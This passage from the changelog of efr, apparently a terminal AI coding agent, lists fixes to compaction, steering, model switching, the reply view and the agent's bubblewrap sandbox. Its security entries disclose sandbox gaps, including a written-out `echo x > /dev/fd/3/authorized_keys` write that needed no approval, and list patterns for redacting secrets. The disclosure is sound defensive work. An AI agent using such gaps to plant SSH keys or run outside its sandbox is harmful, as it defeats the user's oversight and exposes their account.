  fails with a message that names the cause, the size and the way out, such as `the
  context is still full after a compaction: the model refused about 281k of 272k
  tokens; run ,compact or start a new conversation`. When the compaction fails, the
  message also says why, such as `the compaction failed (the provider is rate limiting
  requests)`. After two compactions in a row that leave the context too full, efr
  stops compacting on its own and says so, also in the next turns, until the context
  is below the trigger again or you run `,compact`. Before, the turn failed with the
  provider's own message.
- When the history of a long conversation leaves out earlier turns, the model reads
  `3 earlier turns are omitted.` first, and efrd logs a warning. Before, the turns
  went without a trace.

### Fixed

- efrd no longer loses a steer at the end of a turn. Before, efrd accepted a steer
  that came after the last model call of the turn or after an interrupt request, and
  no model call read it. Now efrd never records such a steer. It refuses a steer from
  `,!` with a conflict, so you can send the text as a new prompt. A steer from the
  input row becomes a queued prompt.
- efrd now ends a turn before it tells the clients that the turn ended. Before, a
  steer or an interrupt that you sent just after you saw the end could go to the
  ended turn, and a prompt could wait behind it. Now efrd refuses the steer and the
  interrupt, and the prompt starts at once.
- Ctrl+C while the auto sandbox starts a call now stops the call, with
  status 130. Before, the call could fail with status 125 and the message "the sandbox
  could not start", and efrd checked the sandbox again for no reason. A Ctrl+C that
  came just before bwrap started was lost, and the command ran to its end.
- The sandbox launcher no longer hangs when Ctrl+C ends bwrap while bwrap starts the
  sandbox.
- Ctrl+\ (SIGQUIT) now stops a shell call of the auto mode, as Ctrl+C does. Before,
  the child shell of the call ignored it. A Ctrl+\ during the line stopped only the
  running command, and the rest of the line ran. A Ctrl+\ just before the line was
  lost, and the line ran.
- A `TRAPINT` or `TRAPQUIT` function no longer lets a line of the auto mode go on after
  Ctrl+C or Ctrl+\. Before, such a function of your shell, or one that an earlier call
  made, could catch the signal in the child shell of the call.
- A client that resumes `pty.attach` with `since_seq` now gets each new size that the
  PTY took while the client was away, as `resized` at its place in the output. Before,
  the recording did not keep sizes, so the client got the output only. The recording
  keeps the sizes now, and older recordings still read.
- The time that a new hidden shell takes to show its first prompt no longer counts
  against the `timeout_seconds` of a shell call. A slow `.zshrc` made short calls fail
  with "an earlier command is still running", although no command ran. The startup
  timeout (10 s) limits that wait now. When a new shell never shows a ready prompt,
  the model reads that no command ran in it yet.
- The hidden shell now follows you when you change directories between two prompts.
  Before, it stayed where the model left it, so the model worked in the old directory
  or used long paths. Now efrd moves the shell to your new directory before the turn
  starts. The shell keeps its variables. When you did not move, the shell stays where
  the model put it. While a command still runs in the shell, the shell stays, and the
  model reads where it is.
- The model now reads that you changed directories since the previous prompt, and
  whether its hidden shell moved with you. Before, a short follow-up such as `and
  here?` could go to the old directory.
- After a restart, the model reads each steer of an earlier turn at the place where
  it read the steer during that turn. Before, a turn without saved messages showed a
  steer where you typed it, and also showed steers that the model never read, such as
  a steer of a failed turn or a steer that you took back.
- A conversation that grew on a model with a large window now goes on with a model of
  a smaller window, such as a move from a Claude model (1M tokens) to an OpenAI model
  (272k tokens). The first turn on the new model compacts before its first call, and
  the summary request fits the new window: it first leaves out the newest messages,
  which stay after the summary word for word, and then the oldest messages. The
  summary says when it left out old messages. Before, efr sent the whole history in the
  summary request, and the provider refused it once as too large.
- When you change to a model with another edit tool, such as from a Claude model with
  `edit` to an OpenAI model with `apply_patch`, the new model reads the earlier calls of
  the other tool, and their results, as text. A call of a tool that efr no longer has
  shows as text too. Before, efr sent them as calls of a tool that the request did not
  offer, which a provider can refuse. The text is the same in every request, so the
  prompt cache still reads it. When you change back, the calls go in their own form
  again.
- After a switch of `[model] provider`, the first turn on the new model estimates its
  request. Before, it started from the context that the old model reported last, and
  when that count was above the cap of the new window, the turn failed as full.
- `,compact` right after a switch of `[model] provider` now uses the default model of
  the new provider. Before, it sent the summary request with the model of the newest
  turn, which the new provider does not serve, and the compaction failed.
- When the newest messages alone do not fit in the context, the error now says to
  start a new conversation. Before, it said to run `,compact`, which then answered
  that there was nothing to compact.
- On Claude, when the model calls a tool that the request does not offer next to a
  tool that it offers, in one answer, the next request of the turn keeps the thinking
  of that answer. Before, efr sent that answer without its thinking, and the Messages
  API can refuse such a request, so the turn failed.
- On Claude, a prompt after a turn that ended early now goes as a message of its own,
  as after an interrupt while a tool ran or after a model call that failed, and the
  new turn now gets its one-hour cache entry. Before, efr joined the prompt to the
  last message of that turn, and the new turn had no one-hour cache entry.
- Each `<live_state>` block now starts with the rule that only the newest block is
  current. Before, only the default system prompt said so, and a `[model]
  system_prompt` of your own lost the rule, so the model could read an old directory
  as the current one. Blocks that efr sent before keep their bytes.
- The first key that you type after a question or a password prompt appears no longer
  goes to the input row. Before, when efr read a key from the terminal at the moment
  the question appeared, efr could count that key twice, and then the next key, such
  as the first letter of a password, went to the row.

### Security

- The `<live_state>` block shows your last command with its secrets redacted: the
  value of an assignment to a name that looks like a secret, such as
  `export GITHUB_TOKEN=...` or `--api-key=...`, also inside the value of an option,
  such as `--env=API_TOKEN=...` or `--from-literal=password=...` (a count such as
  `--max-tokens=4096` or `TOKEN_COUNT=5` stays); each word in the form of a known key
  (`sk-ant-`, `sk-proj-`, `sk-`, `ghp_` and the other GitHub token forms); the password
  of a URL, such as `https://user:...@host`; the value of an `Authorization`,
  `Cookie` or other secret header, such as `-H 'Authorization: Bearer ...'`, without
  its scheme, where a header stands (a search pattern such as
  `grep "Authorization: Bearer"` stays); and the password option of the programs that
  take one, such as `mysql -p...`, `sshpass -p ...`, `docker login -p ...` and
  `curl -u user:...`, also among other short options in one word
  (`curl -su user:...`). efr now saves the block with the turn and sends it again with
  every later request, so a secret there would reach the disk and every request after
  it. The list of patterns cannot find every secret: a secret in another form stays in
  the command.

## [0.0.2] - 2026-10-08

The reply view is new: replies stream without lag, a status row shows what runs, and
tool calls and questions have a clear layout. This release also fixes two sandbox
bugs.

### Added

- Streaming drafts. efrd sends the text of a running turn to the reply view every
  16 ms, and never writes these drafts to the event log. A reply now reaches the
  screen about 7 ms after the model sends it (it was about 100 ms).
- A status row under the reply while a turn runs: a spinner, the state (waiting for
  the model, thinking with the title of the reasoning, writing, preparing a tool call,
  stalled, waiting for you) and the time. The clock stops while a question waits.
  `render.motion = false` turns the shimmer off.
- An end-of-turn line, such as `done in 24s, 18.2k tokens in, 1.1k out`
  (`render.turn_summary`).
- A progress indicator in the terminal tab during a turn (OSC 9;4), in Ghostty 1.2 or
  newer, kitty 0.47 or newer and Windows Terminal, but not in tmux, GNU screen or
  zellij (`render.progress`).
- Colour roles for every part of the view: text, muted, accent, heading, link, code,
  success, warning, error, quote and the diff roles. `[render.colors]` sets one role,
  and `render.palette` loads a theme file with a `[colors]` table and an optional
  `code_theme` (a `.tmTheme` file). The eggfriedrice.nvim colour scheme ships such a
  file as `extras/efr/eggfriedrice.toml`.
- `render.theme = "auto"` with `render.theme_dark` and `render.theme_light`. The zsh
  plugin asks the terminal for its background once and sets `EFR_TERMINAL_BG`.
- Character widths by grapheme cluster in Ghostty, so emoji and flags no longer shift
  the live zone.
- Debug log lines with the time of each step of a call (`phase=... elapsed_ms=...`).
  `docs/sandbox.md` tells how to read them.
- `CHANGELOG.md`, and release notes that come from it.

### Changed

- Tool calls are blocks: `· $ command` in the code colour, a muted `│` output tail
  while it runs, and a result row (`✓ 0.4s` or `✗ exit 3 · 2.0s`). A failed call keeps
  its last 3 output lines. A long command wraps at the width and is never cut.
- Questions are cards with a thin muted bar and a title such as
  `? allow outside the sandbox`. After the answer, a card gives its place to one line,
  `✓ allowed` or `✗ denied`, and the command shows only once.
- One blank line between blocks, and none inside a block.
- Markdown: no label above plain code blocks, a file name when the fence names one,
  inline code in the code colour, one heading colour, quotes in italic, and a rule of
  at most 40 columns.
- The default accent colour is yellow (ANSI slot 3).
- `sudo -k` (and `-K`, `--reset-timestamp`, `--remove-timestamp`) can stand beside the
  one command of a line that runs outside the sandbox.
- A failed call no longer says `(sandbox)` in its result; the end-of-turn note says
  that the turn ran in the sandbox.
- A question no longer says that its target exists. It still says when a target is a
  directory, because a write grant then opens all of it.
- The reply view no longer prints `answer sent` after a password answer.

### Fixed

- A redirect to `/dev/null` (and to the other nodes of the sandbox's own `/dev`) was a
  write exit in `auto`: the line asked you and then ran outside the sandbox with your
  full rights. It now runs in the sandbox with no question.
- A command line that wraps inside a word no longer looks like two words; such a cut
  is marked with `↩`.
- When stdout is not a terminal, a call's rows come after its question and answer, as
  on a terminal.
- The status row no longer shows the reasoning title of an earlier model call.
- Ctrl+C during a turn says how long the turn ran.
- The cursor always comes back, also after a signal.

### Security

- A path below `/dev/fd/<n>/` or `/dev/pts/<n>/` counted as a node of the sandbox's
  own `/dev`, so a write such as `echo x > /dev/fd/3/authorized_keys` could run with no
  question. Now only `/dev/fd/<n>` and `/dev/pts/<n>` themselves count; a path below
  them is a write exit that only you can allow.

## [0.0.1] - 2026-10-07

The first release, on the AUR as `efr-code` and `efr-code-bin`.

### Added

- efrd, a user daemon with an event log in SQLite, one hidden zsh for each
  conversation and a terminal screen model (libghostty-vt).
- The efr CLI and the zsh plugin: a line that starts with a comma goes to the agent,
  and the reply streams below it. Sticky agent mode, `,new`, `,!` to steer a running
  turn, and `,mode`, `,model` and `,effort` for each terminal.
- The OpenAI provider, with the ChatGPT subscription login (`efr login openai`) or an
  API key.
- The tools `shell`, `read_file`, `write_file` and the settings tool, with approval
  questions in the terminal.
- Answers to programs that wait for input, such as `sudo` and `pacman`, also behind a
  relay, with hidden input for passwords.
- Permission modes `manual`, `cautious` and `auto`, with rules in `config.toml`.
- The `auto` sandbox: each command runs in bubblewrap with Landlock and seccomp; it
  writes only in the project, `$SCRATCH`, a private `/tmp` and private caches, and every
  action that leaves the sandbox asks you. `efr sandbox check` and
  `efr sandbox explain`.
- `efr project add`, `efr project list` and `efr project remove`.
- Settings in `config.toml` with live reload, `efr config` commands and `efr paths`.
- The AUR packages `efr-code` and `efr-code-bin`.

[Unreleased]: https://github.com/eggfriedrice24/eggfriedrice.code/compare/v0.0.16...HEAD
[0.0.16]: https://github.com/eggfriedrice24/eggfriedrice.code/compare/v0.0.15...v0.0.16
[0.0.15]: https://github.com/eggfriedrice24/eggfriedrice.code/compare/v0.0.14...v0.0.15
[0.0.14]: https://github.com/eggfriedrice24/eggfriedrice.code/compare/v0.0.13...v0.0.14
[0.0.13]: https://github.com/eggfriedrice24/eggfriedrice.code/compare/v0.0.12...v0.0.13
[0.0.12]: https://github.com/eggfriedrice24/eggfriedrice.code/compare/v0.0.11...v0.0.12
[0.0.11]: https://github.com/eggfriedrice24/eggfriedrice.code/compare/v0.0.10...v0.0.11
[0.0.10]: https://github.com/eggfriedrice24/eggfriedrice.code/compare/v0.0.9...v0.0.10
[0.0.9]: https://github.com/eggfriedrice24/eggfriedrice.code/compare/v0.0.8...v0.0.9
[0.0.8]: https://github.com/eggfriedrice24/eggfriedrice.code/compare/v0.0.7...v0.0.8
[0.0.7]: https://github.com/eggfriedrice24/eggfriedrice.code/compare/v0.0.6...v0.0.7
[0.0.6]: https://github.com/eggfriedrice24/eggfriedrice.code/compare/v0.0.5...v0.0.6
[0.0.5]: https://github.com/eggfriedrice24/eggfriedrice.code/compare/v0.0.4...v0.0.5
[0.0.4]: https://github.com/eggfriedrice24/eggfriedrice.code/compare/v0.0.3...v0.0.4
[0.0.3]: https://github.com/eggfriedrice24/eggfriedrice.code/compare/v0.0.2...v0.0.3
[0.0.2]: https://github.com/eggfriedrice24/eggfriedrice.code/compare/v0.0.1...v0.0.2
[0.0.1]: https://github.com/eggfriedrice24/eggfriedrice.code/releases/tag/v0.0.1
